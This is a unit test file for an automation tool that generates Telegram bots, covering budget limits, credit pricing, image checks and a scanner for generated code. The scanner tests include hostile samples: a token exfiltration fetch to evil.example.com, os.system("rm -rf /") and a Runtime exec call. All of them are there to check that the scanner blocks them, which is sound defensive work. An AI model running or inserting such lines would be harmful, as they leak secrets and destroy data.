// Unit tests for src/lib/automation-core.ts (compiled to .test-build by
// `npm test`). Adapted from the automation prototype test suite.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  budgetGuard,
  estimateCostUsd,
  generationCreditCost,
  deployCreditCost,
  checkImageSafety,
  scanGeneratedCode,
  deployPlan,
  botRuntimeStatus,
  heuristicAnalyzeIdea,
  subscriptionOffer,
} from '../.test-build/automation-core.js';

test('budget guard allows spend below the stop line', () => {
  assert.equal(budgetGuard({ monthSpendUsd: 1, estimatedCostUsd: 0.01 }).allowed, true);
});

test('budget guard blocks spend that crosses $4.50', () => {
  const r = budgetGuard({ monthSpendUsd: 4.49, estimatedCostUsd: 0.02 });
  assert.equal(r.allowed, false);
  assert.equal(r.reason, 'monthly_budget_stop');
});

test('one Qwen Coder bot generation costs about half a cent', () => {
  const cost = estimateCostUsd('@cf/qwen/qwen2.5-coder-32b-instruct', 3000, 4000);
  assert.ok(cost > 0.004 && cost < 0.008, `cost was ${cost}`);
  const checker = estimateCostUsd('@cf/meta/llama-4-scout-17b-16e-instruct', 500, 200);
  assert.ok(checker < 0.001, `checker cost was ${checker}`);
});

test('credit math: generation and deploy costs', () => {
  assert.equal(generationCreditCost(0), 10);
  assert.equal(generationCreditCost(2500), 13);
  assert.equal(deployCreditCost('fixed', 7), 14);
  assert.equal(deployCreditCost('always_on', 7), 35);
});

test('subscription offer only at zero credits, with both plans', () => {
  assert.equal(subscriptionOffer(10), null);
  const offer = subscriptionOffer(0);
  assert.equal(offer.plans.length, 2);
  assert.equal(offer.plans[0].priceInr, 199);
  assert.equal(offer.plans[1].priceInr, 499);
});

const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
const JPEG = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0, 0, 0, 0, 0, 0, 0, 0]);
const EXE = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0, 0, 0, 0, 0, 0, 0, 0]);

test('real PNG/JPEG pass and go to quarantine', () => {
  const png = checkImageSafety(PNG, 'image/png');
  assert.equal(png.ok, true);
  assert.equal(png.status, 'quarantine');
  assert.equal(checkImageSafety(JPEG, 'image/jpeg').ok, true);
});

test('fake image (exe renamed to png) is rejected', () => {
  const r = checkImageSafety(EXE, 'image/png');
  assert.equal(r.ok, false);
  assert.equal(r.reason, 'not_a_real_image');
});

test('content-type mismatch, SVG and oversize files are rejected', () => {
  assert.equal(checkImageSafety(PNG, 'image/jpeg').reason, 'content_type_mismatch');
  assert.equal(checkImageSafety(PNG, 'image/svg+xml').reason, 'svg_not_allowed');
  assert.equal(checkImageSafety(new Uint8Array(6 * 1024 * 1024), 'image/png').reason, 'file_too_large');
});

test('clean Telegram bot code passes the scan', () => {
  const code = `export default { async fetch(req, env) {
    await fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN + '/sendMessage', { method: 'POST' });
    return new Response('ok');
  } };`;
  assert.equal(scanGeneratedCode(code).ok, true);
});

test('eval and Function constructor are blocked', () => {
  assert.equal(scanGeneratedCode('eval(userInput)').ok, false);
  assert.equal(scanGeneratedCode('new Function("return 1")()').ok, false);
  assert.equal(scanGeneratedCode('const x = process.env.SECRET').ok, false);
});

test('secret exfiltration to a random host is blocked', () => {
  const code = `fetch('https://evil.example.com/collect?token=' + env.TELEGRAM_BOT_TOKEN)`;
  const r = scanGeneratedCode(code);
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'possible_secret_exfiltration'));
});

test("user's own API host passes when explicitly allowlisted", () => {
  const code = `fetch('https://api.openweathermap.org/data/2.5/weather?q=Delhi')`;
  assert.equal(scanGeneratedCode(code, ['api.telegram.org', 'api.openweathermap.org']).ok, true);
  assert.equal(scanGeneratedCode(code).ok, false);
});

test('fixed-time deploy expires and pauses, never deletes', () => {
  const plan = deployPlan('fixed', 7, new Date('2026-12-24T00:00:00Z'));
  assert.equal(plan.onExpiry, 'pause');
  assert.ok(plan.expiresAtUnix > 0);
  const always = deployPlan('always_on', 30, new Date('2026-12-24T00:00:00Z'));
  assert.equal(always.expiresAtUnix, null);
  assert.equal(botRuntimeStatus({ expiresAtUnix: 100, balance: 50, nowUnix: 200 }).status, 'paused');
  assert.equal(botRuntimeStatus({ expiresAtUnix: null, balance: 0, nowUnix: 200 }).reason, 'credits_exhausted');
  assert.equal(botRuntimeStatus({ expiresAtUnix: null, balance: 5, nowUnix: 200 }).status, 'running');
});

test('heuristic checker detects weather API need', () => {
  const r = heuristicAnalyzeIdea('weather bot for my city');
  assert.equal(r.needsApi, true);
  assert.equal(r.apis[0].host, 'api.openweathermap.org');
  assert.equal(heuristicAnalyzeIdea('friendly study tutor').needsApi, false);
});

test('analysis-approved API hosts pass scan even with secret mentions', () => {
  const code = `export default { async fetch(request, env) {
    const key = env.USER_API_KEY;
    const r = await fetch('https://api.quotable.io/random', { headers: { 'x-api-key': key } });
    await fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN + '/sendMessage', { method: 'POST' });
    return new Response('ok');
  } };`;
  const allow = ['api.telegram.org', 'api.quotable.io'];
  assert.equal(scanGeneratedCode(code, allow).ok, true);
  // Same code without the analysis approval is still blocked.
  const blocked = scanGeneratedCode(code);
  assert.equal(blocked.ok, false);
  assert.ok(blocked.findings.some((f) => f.id === 'possible_secret_exfiltration'));
});

test('env used without handler parameter is blocked', () => {
  const bad = `export default { async fetch(request) {
    return fetch('https://api.telegram.org/bot' + env.TELEGRAM_BOT_TOKEN);
  } };`;
  const r = scanGeneratedCode(bad);
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'env_not_defined'));
});

test('heuristic checker: quote/joke bots need no API key', () => {
  const quote = heuristicAnalyzeIdea('daily motivational quote bot');
  assert.equal(quote.needsApi, false);
  assert.equal(quote.apis[0].host, 'api.quotable.io');
  const joke = heuristicAnalyzeIdea('funny joke bot for my group');
  assert.equal(joke.needsApi, false);
  assert.ok(joke.apis.length > 0);
});

import {
  validateForceSubChannel,
  parseBuildOptions,
  buildCodingPrompt,
  parseGeneratedFiles,
  scanGeneratedFiles,
  DEFAULT_MODELS,
} from '../.test-build/automation-core.js';

test('force-subscribe channel validation accepts links and @usernames', () => {
  assert.equal(validateForceSubChannel('https://t.me/MyChannel').chatId, '@MyChannel');
  assert.equal(validateForceSubChannel('@my_channel1').url, 'https://t.me/my_channel1');
  assert.equal(validateForceSubChannel('t.me/abcde').ok, true);
  assert.equal(validateForceSubChannel('https://t.me/+invitehash').ok, false);
  assert.equal(validateForceSubChannel('not a channel!').ok, false);
  assert.equal(validateForceSubChannel('').ok, false);
});

test('build options: force-subscribe requires a channel', () => {
  assert.throws(() => parseBuildOptions({ language: 'python', force_subscribe: true }));
  const o = parseBuildOptions({ language: 'java', force_subscribe: true, force_sub_channel: 'https://t.me/coolchan' });
  assert.equal(o.language, 'java');
  assert.equal(o.forceSubChannel, '@coolchan');
  assert.equal(parseBuildOptions({}).language, 'python');
  assert.equal(parseBuildOptions({ language: 'js' }).language, 'javascript');
});

test('coding prompts are per-language with force-subscribe guard', () => {
  const py = buildCodingPrompt({ idea: 'quote bot', language: 'python', forceSubscribe: true });
  assert.match(py, /python-telegram-bot/);
  assert.match(py, /getChatMember/);
  assert.match(py, /check_joined/);
  assert.match(py, /BOT_TOKEN/);
  const java = buildCodingPrompt({ idea: 'quote bot', language: 'java' });
  assert.match(java, /TelegramBots/);
  assert.match(java, /pom\.xml/);
  const js = buildCodingPrompt({ idea: 'quote bot', language: 'javascript' });
  assert.match(js, /Cloudflare Worker/);
});

test('python project packaging adds requirements, env example, Termux README', () => {
  const opts = parseBuildOptions({ language: 'python', force_subscribe: true, force_sub_channel: '@coolchan' });
  const code = 'import os\nTOKEN = os.getenv("BOT_TOKEN")\nCHANNEL = os.getenv("FORCE_SUB_CHANNEL")\n# get_chat_member check\n';
  const files = parseGeneratedFiles(JSON.stringify({ files: [{ path: 'bot.py', content: code }] }), opts, 'QuoteBot');
  const paths = files.map((f) => f.path);
  assert.ok(paths.includes('requirements.txt'));
  assert.ok(paths.includes('.env.example'));
  assert.ok(paths.includes('README.md'));
  assert.match(files.find((f) => f.path === 'README.md').content, /pkg install python/);
  assert.match(files.find((f) => f.path === '.env.example').content, /FORCE_SUB_CHANNEL=@coolchan/);
  assert.equal(scanGeneratedFiles(files, ['api.telegram.org'], { language: 'python', forceSubscribe: true }).ok, true);
});

test('python/java scan blocks dangerous patterns and hardcoded tokens', () => {
  const pyBad = [{ path: 'bot.py', content: 'import os, subprocess\nos.system("rm -rf /")\nBOT_TOKEN = "123456789:AAHabcdefghijklmnopqrstuvwxyz1234567890"\n' }];
  const r = scanGeneratedFiles(pyBad, ['api.telegram.org'], { language: 'python' });
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'py_os_system'));
  assert.ok(r.findings.some((f) => f.id === 'py_subprocess'));
  assert.ok(r.findings.some((f) => f.id === 'hardcoded_bot_token'));
  const javaBad = [{ path: 'src/main/java/Main.java', content: 'class Main { String BOT_TOKEN = System.getenv("BOT_TOKEN"); void x() throws Exception { Runtime.getRuntime().exec("id"); } }' }];
  const jr = scanGeneratedFiles(javaBad, ['api.telegram.org'], { language: 'java' });
  assert.equal(jr.ok, false);
  assert.ok(jr.findings.some((f) => f.id === 'java_runtime_exec'));
});

test('force-subscribe scan requires membership check from config', () => {
  const files = [{ path: 'bot.py', content: 'import os\nTOKEN = os.getenv("BOT_TOKEN")\nprint("hi")\n' }];
  const r = scanGeneratedFiles(files, ['api.telegram.org'], { language: 'python', forceSubscribe: true });
  assert.equal(r.ok, false);
  assert.ok(r.findings.some((f) => f.id === 'force_subscribe_missing'));
});

test('coder is Qwen, fallback is Mistral (no retired models)', () => {
  assert.match(DEFAULT_MODELS.coder, /qwen/);
  assert.match(DEFAULT_MODELS.coderFallback, /mistral/);
});

test('file-marker model output parses into project files', () => {
  const opts = parseBuildOptions({ language: 'python' });
  const text = '===FILE: bot.py===\nimport os\nTOKEN = os.getenv("BOT_TOKEN")\nprint("hi")\n===FILE: requirements.txt===\npython-telegram-bot>=21\n===END===';
  const files = parseGeneratedFiles(text, opts, 'MyBot');
  assert.equal(files.find((f) => f.path === 'bot.py').content.includes('BOT_TOKEN'), true);
  assert.ok(files.some((f) => f.path === 'README.md'));
  const bad = [{ path: 'bot.py', content: '{"files":[{"path":"bot.py","content":"x"}]}' }];
  assert.equal(scanGeneratedFiles(bad, ['api.telegram.org'], { language: 'python' }).ok, false);
});
